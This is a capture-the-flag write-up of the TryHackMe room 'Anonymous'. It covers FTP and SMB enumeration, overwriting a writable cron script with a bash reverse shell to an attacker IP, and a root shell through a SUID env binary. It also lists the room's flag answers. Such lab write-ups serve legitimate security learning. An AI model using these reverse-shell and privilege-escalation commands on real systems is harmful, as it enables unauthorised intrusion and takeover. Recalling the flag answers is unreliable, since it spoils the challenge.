---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cronjob
  - ftp
  - gtfobins
  - linux
  - privesc
  - smb
  - suid
  - suid-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Anonymous — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** FTP / SMB / Cronjob / SUID Privesc
- **Link:** https://tryhackme.com/r/room/anonymous

---

## Summary

Linux box with FTP (anonymous login), SMB, and SSH. The SMB share `pics` contains dog pictures and is a steganography rabbit hole. The real path is FTP: the `scripts` directory contains a `clean.sh` script that runs on a cron schedule and is writable via FTP. Replace it with a reverse shell payload, wait for the cron to fire, and catch a shell as `namelessone`. Privesc is via a SUID misconfiguration on `/usr/bin/env`, which provides a trivial root shell through GTFOBins.

---

## Flags

| Question | Answer |
|----------|--------|
| How many ports are open? | `4` |
| What service is running on port 21? | `ftp` |
| What service is running on ports 139 and 445? | `smb` |
| What's the share called? | `pics` |
| user.txt | `90d6f992585815ff991e68748c414740` |
| root.txt | `4d930091c31a622a7ed10f27999af363` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
21/tcp  open  ftp         vsftpd 2.0.8 or later (Anonymous login allowed)
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu
139/tcp open  netbios-ssn Samba smbd
445/tcp open  netbios-ssn Samba smbd
```

Nmap scripts confirm FTP anonymous login is permitted.

### FTP Enumeration

```bash
ftp <TARGET_IP>
# Login: anonymous (no password)

ftp> cd scripts
ftp> ls
  clean.sh          — cleanup script (runs periodically via cron)
  removed_files.log — log output from clean.sh
  to_do.txt         — "I really need to disable the anonymous login..."
```

**clean.sh contents:**
```bash
#!/bin/bash
tmp_files=0
if [ $(ls /tmp | wc -l) != 0 ]; then
    rm -rf /tmp/*
    echo "Cleaned /tmp directory" >> /var/ftp/scripts/removed_files.log
fi
```

**removed_files.log** shows repeated entries with timestamps, confirming the script executes on a regular schedule (cron job).

> [!note] Writable FTP Directory
> The `scripts` directory is writable by the anonymous FTP user. This means we can upload (PUT) files, including replacing `clean.sh` with a malicious version.

### SMB Enumeration

```bash
smbclient -L //<TARGET_IP> -N
```

```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
pics            Disk      My SMB Share
IPC$            IPC       IPC Service
```

```bash
smbclient //<TARGET_IP>/pics -N
smb: \> ls
  corgo2.jpg
  puppos.jpeg
```

> [!warning] SMB is a Rabbit Hole
> The `pics` share contains two dog images. Steganography analysis (steghide, zsteg, binwalk, exiftool) yields nothing. These are just pictures of dogs. Move on.

---

## Exploitation -- FTP Cronjob Hijack

### Replace clean.sh with Reverse Shell

Create a malicious `clean.sh` on the attacker machine:

```bash
echo "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1" > clean.sh
```

Upload it via FTP, overwriting the original:

```bash
ftp <TARGET_IP>
# Login: anonymous
ftp> cd scripts
ftp> put clean.sh
ftp> chmod 777 clean.sh
ftp> bye
```

### Catch the Shell

Start a listener:
```bash
nc -lnvp 4444
```

Wait ~30-60 seconds for the cron job to execute the modified script:

```
namelessone@anonymous:~$ id
uid=1000(namelessone) gid=1000(namelessone) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
```

### User Flag

```bash
cat /home/namelessone/user.txt
# 90d6f992585815ff991e68748c414740
```

---

## Privilege Escalation -- SUID env Binary

### SUID Discovery

```bash
find / -user root -perm -u=s 2>/dev/null
```

Among the results:
```
/usr/bin/env
```

### GTFOBins Exploitation

`/usr/bin/env` with SUID allows spawning a shell that inherits the elevated privileges:

```bash
/usr/bin/env /bin/bash -p

root@anonymous:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# 4d930091c31a622a7ed10f27999af363
```

> [!note] Alternative Privesc Paths
> LinPEAS identifies several other potential escalation vectors on this box including PwnKit (CVE-2021-4034) and lxd group membership. The SUID `env` binary is the cleanest and most direct path.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Steganography on corgo2.jpg / puppos.jpeg | Just dog pictures, no hidden data |
| SMB share further enumeration | Only contains the two images, nothing else |
| to_do.txt analysis | Just a note about disabling anonymous login, no useful intel |
| SSH brute-force | No credentials discovered for SSH, FTP is the entry point |

---

## Bad Habits This Room Catches

> [!danger] **`find / -perm -u=s 2>/dev/null` — Then Cross-Reference Every Result with GTFOBins**
> `/usr/bin/env` with SUID is a one-command root shell. But it's buried in a list of 15+ standard SUID binaries. If you don't systematically check each one against GTFOBins, you'll miss it. The habit: run the find command, copy every non-standard result, and look each one up. `env` is in GTFOBins with a trivial shell escape.

> [!danger] **Check FTP Write Permissions — Not Just Read**
> The FTP anonymous user can upload files to the `scripts` directory. Most beginners download files from FTP and move on. But `put` (upload) is the actual attack vector here — replacing `clean.sh` with a reverse shell. Always test `put testfile.txt` to check if FTP allows writes.

---

## Don't Walk Into This

> [!warning] **Spending Time on Steganography Because the SMB Share Has Images**
> The `pics` share has dog pictures. The instinct is "images in a CTF = steganography." But `steghide`, `binwalk`, `zsteg`, and `exiftool` all find nothing because there's nothing hidden. The images are a deliberate time waste. If stego tools find nothing after two attempts, move on. The FTP writable script is the real path.

---

## Key Lessons

> [!tip] Writable FTP + Cron = Instant Foothold
> When FTP allows anonymous write access and a script in the FTP directory runs on a schedule, you have a textbook cronjob hijack. The `removed_files.log` growing over time is the giveaway that the script executes automatically.

> [!tip] Room Name as a Hint
> "Anonymous" points directly at anonymous FTP login as the intended entry vector. Room names on THM are almost always thematic hints.

> [!tip] SUID env is a Free Root
> `/usr/bin/env` with SUID is one of the simplest GTFOBins privesc paths. It spawns a child process that inherits SUID privileges. Always check `find / -user root -perm -u=s 2>/dev/null` early in post-exploitation.

> [!tip] Don't Get Stuck on Rabbit Holes
> The SMB share with pictures is designed to waste your time on steganography. If analysis tools find nothing after a reasonable effort, move on and explore other attack surfaces.

> [!tip] Check Group Memberships
> The `namelessone` user is in the `lxd` group, which is another well-known privesc vector (container escape). Multiple paths to root exist on this box.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2021-4034 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**Container security** — containers are not security boundaries. Always enumerate container networking and escape paths.

## Tools Used

- `nmap`
- `ftp` (anonymous login + file upload)
- `smbclient` (share enumeration)
- `nc` (reverse shell listener)
- `find` (SUID binary discovery)
- GTFOBins reference
- LinPEAS (optional, for comprehensive enumeration)

---

## Tags

#ctf #thm #tryhackme #ftp #smb #cronjob #suid #gtfobins #privesc #linux

---

*TryHackMe — Anonymous | Pwned*
